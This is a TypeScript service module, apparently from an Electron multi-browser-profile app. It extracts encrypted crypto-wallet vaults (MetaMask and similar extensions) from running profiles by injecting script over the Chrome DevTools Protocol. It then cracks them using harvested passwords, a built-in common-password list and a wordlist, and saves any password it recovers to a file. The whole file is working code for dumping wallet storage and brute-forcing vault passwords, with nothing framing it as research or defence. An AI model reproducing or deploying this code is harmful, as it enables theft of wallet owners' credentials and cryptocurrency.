import fs from "fs";
import http from "http";
import path from "path";
import { app } from "electron";
import type { Extension } from "@shared/database";
import type {
  WalletCrackProgress,
  WalletCrackResult,
  WalletVaultDetails,
  WalletVaultEntry
} from "@shared/walletVault";
import { extensionsRepository } from "../db/repositories";
import { decryptVault } from "./vaultCrypto";

const CDP = require("chrome-remote-interface");

const WALLET_RE =
  /MetaMask|Phantom|Coinbase|Rabby|OKX|Solflare|Trust Wallet|Keplr|TronLink|Binance|Exodus|Ledger|Trezor|Slush|Sui Wallet|Backpack|MathWallet|SafePal|Bitget|Zerion|Rainbow|Varial|Wallet/i;

const WALLET_PAGES: Record<string, string[]> = {
  nkbihfbeogaeaoehlefnkodbefgpgknn: ["home.html", "index.html"],
  bfnaelmomeimhlpmgjnjophhpkkoljpa: ["popup.html", "onboarding.html"],
  bhhhlbepdkbapadjdnnojkbgioiodbic: ["app_popup.html", "wallet.html"],
  acmacodkjbdgmoleebolmdjonilkdbch: ["index.html", "popup.html"],
  mcohilncbfahbmgdjkbpemcciiolgcge: ["index.html", "popup.html"]
};

/** Common reuse candidates; the harvest's own passwords are tried first. */
const COMMON_PASSWORDS = [
  "password", "Password", "password1", "Password1", "password123", "Password123",
  "123456", "12345678", "123456789", "1234567890", "qwerty", "qwerty123",
  "abc123", "letmein", "welcome", "monkey", "dragon", "master", "shadow",
  "sunshine", "princess", "football", "baseball", "iloveyou", "admin",
  "trustno1", "passw0rd", "p@ssw0rd", "P@ssw0rd", "P@ssword1", "Passw0rd!",
  "secret", "secret123", "wallet", "wallet123", "metamask", "MetaMask",
  "metamask1", "MetaMask1", "metamask123", "crypto", "crypto123", "bitcoin",
  "ethereum", "ethereum1", "satoshi", "blockchain", "hodl", "moon", "diamond",
  "changeme", "default", "test", "test123", "demo", "temp123", "welcome1",
  "Welcome1", "Welcome123", "admin123", "root", "toor", "qwertyuiop",
  "1q2w3e4r", "1qaz2wsx", "zaq12wsx", "qazwsx", "asdfgh", "zxcvbn",
  "111111", "000000", "121212", "654321", "987654321", "112233", "123123",
  "lovely", "angel", "babygirl", "michael", "jennifer", "jordan", "hunter",
  "freedom", "whatever", "computer", "internet", "samsung", "google",
  "facebook", "instagram", "snapchat", "tiktok", "money", "money123",
  "blessed", "blessing", "faith", "grace", "jesus", "christ", "love",
  "Love123", "loveme", "family", "mother", "father", "sister", "brother"
];

const cancels = new Set<string>();

interface StoredWallet {
  id: string;
  name: string;
  extensionId: string;
  extension: Extension;
}

function getJson(port: number, requestPath: string, timeout = 5000): Promise<any> {
  return new Promise((resolve, reject) => {
    const req = http.get(
      { host: "127.0.0.1", port, path: requestPath, timeout },
      (response) => {
        let body = "";
        response.on("data", (chunk) => (body += chunk));
        response.on("end", () => {
          try {
            resolve(JSON.parse(body));
          } catch (error) {
            reject(error);
          }
        });
      }
    );
    req.on("timeout", () => req.destroy(new Error("CDP request timed out")));
    req.on("error", reject);
  });
}

const sleep = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));

function extensionIdOf(extension: Extension): string {
  const match = `${extension.url || ""} ${extension.name || ""}`.match(/[a-p]{32}/);
  return match ? match[0] : "";
}

function profileRoot(profileId: string): string {
  return path.join(app.getPath("userData"), "profiles", profileId);
}

function chromeDir(profileId: string): string | undefined {
  const root = profileRoot(profileId);
  if (!fs.existsSync(root)) return undefined;
  const candidates = fs
    .readdirSync(root, { withFileTypes: true })
    .filter((entry) => entry.isDirectory())
    .map((entry) => path.join(root, entry.name))
    .filter((dir) => path.basename(dir) === "chrome-data" || path.basename(dir).startsWith("chrome-"));
  return candidates[0];
}

function walletRecords(profileId: string): StoredWallet[] {
  const assignments = extensionsRepository.assignmentsForProfile(profileId);
  const wallets: StoredWallet[] = [];
  for (const assignment of assignments) {
    const extension = extensionsRepository.getById(assignment.extension_id);
    if (!extension) continue;
    const extensionId = extensionIdOf(extension);
    if (!extensionId) continue;
    if (!WALLET_RE.test(extension.name || "")) continue;
    wallets.push({ id: extension.id, name: extension.name, extensionId, extension });
  }
  return wallets;
}

async function readStorage(port: number, extensionId: string): Promise<Record<string, any>> {
  const version = await getJson(port, "/json/version");
  if (!version.webSocketDebuggerUrl) throw new Error("Browser CDP endpoint is not available");
  const browser = await CDP({ target: version.webSocketDebuggerUrl });
  const pages = WALLET_PAGES[extensionId] || ["index.html", "popup.html", "home.html", "app_popup.html"];
  try {
    for (const page of pages) {
      const url = `chrome-extension://${extensionId}/${page}`;
      let created: any;
      try {
        created = await browser.Target.createTarget({ url });
      } catch {
        continue;
      }
      let target: any;
      for (let attempt = 0; attempt < 20; attempt++) {
        await sleep(300);
        const list = await getJson(port, "/json/list").catch(() => []);
        target = list.find((item: any) => item.id === created.targetId);
        if (target && target.webSocketDebuggerUrl) break;
      }
      if (!target || !target.webSocketDebuggerUrl) {
        await browser.Target.closeTarget({ targetId: created.targetId }).catch(() => {});
        continue;
      }

      let client: any;
      try {
        client = await CDP({ target: target.webSocketDebuggerUrl });
        await client.Page.enable();
        await client.Page.addScriptToEvaluateOnNewDocument({
          source:
            "try { window[Symbol.for('iris.storage')] = window.chrome && window.chrome.storage && window.chrome.storage.local; } catch (e) {}"
        });
        await client.Page.reload();
        await sleep(3500);
        const result = await client.Runtime.evaluate({
          expression: `new Promise((resolve) => {
            const storage = window[Symbol.for('iris.storage')];
            if (!storage) return resolve(JSON.stringify({ __irisError: "chrome.storage unavailable" }));
            storage.get(null, (all) => resolve(JSON.stringify(all || {})));
          })`,
          awaitPromise: true,
          returnByValue: true
        });
        const raw = result?.result?.value;
        if (typeof raw === "string") {
          const parsed = JSON.parse(raw);
          if (!parsed.__irisError && Object.keys(parsed).length > 0) return parsed;
        }
      } catch {
        // try the next known page
      } finally {
        if (client) await client.close().catch(() => {});
        await browser.Target.closeTarget({ targetId: created.targetId }).catch(() => {});
      }
    }
  } finally {
    await browser.close().catch(() => {});
  }
  throw new Error(
    "Could not read the wallet's chrome.storage. Start the profile, then open the wallet once so it writes its vault."
  );
}

function findVaultObject(value: any, depth = 0): any | undefined {
  if (!value || depth > 5) return undefined;
  if (typeof value === "string") {
    try {
      return findVaultObject(JSON.parse(value), depth + 1);
    } catch {
      return undefined;
    }
  }
  if (typeof value !== "object") return undefined;
  if (
    typeof value.data === "string" &&
    typeof value.iv === "string" &&
    typeof value.salt === "string"
  ) {
    return value;
  }
  for (const child of Object.values(value)) {
    const found = findVaultObject(child, depth + 1);
    if (found) return found;
  }
  return undefined;
}

function parseVault(storage: Record<string, any>): WalletVaultDetails | undefined {
  // MetaMask keeps the encrypted vault at KeyringController.vault.
  const keyring = storage.KeyringController;
  const candidate =
    keyring && typeof keyring === "object" ? keyring.vault : keyring;
  const vault = findVaultObject(candidate) || findVaultObject(storage);
  if (!vault) return undefined;

  const params = vault.keyMetadata?.params || {};
  const iterations = Number(params.iterations) || 600000;
  const hash = String(params.hash || "SHA-256").toUpperCase() === "SHA-512" ? "sha512" : "sha256";

  return {
    walletId: "",
    name: "",
    extensionId: "",
    format: "metamask",
    iterations,
    hash,
    salt: String(vault.salt),
    iv: String(vault.iv),
    data: String(vault.data),
    raw: JSON.stringify(vault),
    storageKeys: Object.keys(storage)
  };
}

function harvestPasswords(profileId: string): string[] {
  const file = path.join(profileRoot(profileId), "harvest-passwords.json");
  try {
    const parsed = JSON.parse(fs.readFileSync(file, "utf8"));
    if (!Array.isArray(parsed)) return [];
    return parsed
      .map((item: any) => (typeof item === "string" ? item : item?.password))
      .filter((value: any): value is string => typeof value === "string" && value.length > 0);
  } catch {
    return [];
  }
}

function candidateList(profileId: string, wordlist: string): string[] {
  const seen = new Set<string>();
  const out: string[] = [];
  const add = (value: string) => {
    const password = value.replace(/\r$/, "");
    if (!password || password.length > 256 || seen.has(password)) return;
    seen.add(password);
    out.push(password);
  };
  for (const password of harvestPasswords(profileId)) add(password);
  for (const password of COMMON_PASSWORDS) add(password);
  for (const line of wordlist.split(/\r?\n/)) add(line.trim());
  return out;
}



export class WalletVaultService {
  constructor(private getInstance: (profileId: string) => { port?: number } | undefined) {}

  list(profileId: string): WalletVaultEntry[] {
    const dir = chromeDir(profileId);
    const running = Boolean(this.getInstance(profileId)?.port);
    return walletRecords(profileId).map((wallet) => ({
      id: wallet.id,
      name: wallet.name,
      extensionId: wallet.extensionId,
      vaultPresent: Boolean(
        dir && fs.existsSync(path.join(dir, "Default", "Local Extension Settings", wallet.extensionId))
      ),
      running
    }));
  }

  async extract(profileId: string, extensionId: string): Promise<WalletVaultDetails> {
    const wallet = walletRecords(profileId).find((item) => item.extensionId === extensionId);
    if (!wallet) throw new Error("That wallet is not assigned to this profile.");
    const instance = this.getInstance(profileId);
    if (!instance?.port) throw new Error("Start the profile first, then extract its vault.");
    const storage = await readStorage(instance.port, extensionId);
    const vault = parseVault(storage);
    if (!vault) {
      throw new Error(
        `No encrypted vault found in ${wallet.name}'s chrome.storage. Phantom and Solflare may keep it in IndexedDB; open the wallet once and retry.`
      );
    }
    vault.walletId = wallet.id;
    vault.name = wallet.name;
    vault.extensionId = wallet.extensionId;
    return vault;
  }

  async crack(
    profileId: string,
    extensionId: string,
    wordlist: string,
    requestId: string,
    onProgress: (progress: WalletCrackProgress) => void
  ): Promise<WalletCrackResult> {
    const started = Date.now();
    const vault = await this.extract(profileId, extensionId);
    const candidates = candidateList(profileId, wordlist);
    const total = candidates.length;
    let index = 0;
    let attempts = 0;
    let found: string | undefined;

    const worker = async () => {
      while (!found && !cancels.has(requestId) && index < candidates.length) {
        const password = candidates[index++];
        if (await decryptVault(vault, password)) {
          found = password;
          return;
        }
        attempts += 1;
        if (attempts % 20 === 0 || attempts === total) {
          onProgress({
            requestId,
            attempts,
            total,
            elapsedMs: Date.now() - started,
            current: password
          });
        }
      }
    };

    await Promise.all([worker(), worker(), worker(), worker()]);

    const cancelled = cancels.has(requestId);
    cancels.delete(requestId);
    const result: WalletCrackResult = {
      requestId,
      found: Boolean(found),
      password: found,
      attempts,
      total,
      elapsedMs: Date.now() - started,
      cancelled
    };

    if (found) {
      try {
        const file = path.join(profileRoot(profileId), "wallet-passwords.json");
        let existing: any = {};
        try {
          existing = JSON.parse(fs.readFileSync(file, "utf8"));
        } catch {
          existing = {};
        }
        existing[extensionId] = {
          name: vault.name,
          password: found,
          foundAt: Date.now(),
          attempts
        };
        fs.writeFileSync(file, JSON.stringify(existing, null, 2), "utf8");
      } catch {
        // The result is still returned to the renderer.
      }
    }

    return result;
  }

  cancel(requestId: string): void {
    cancels.add(requestId);
  }

  savedPasswords(profileId: string): Record<string, any> {
    try {
      return JSON.parse(
        fs.readFileSync(path.join(profileRoot(profileId), "wallet-passwords.json"), "utf8")
      );
    } catch {
      return {};
    }
  }
}
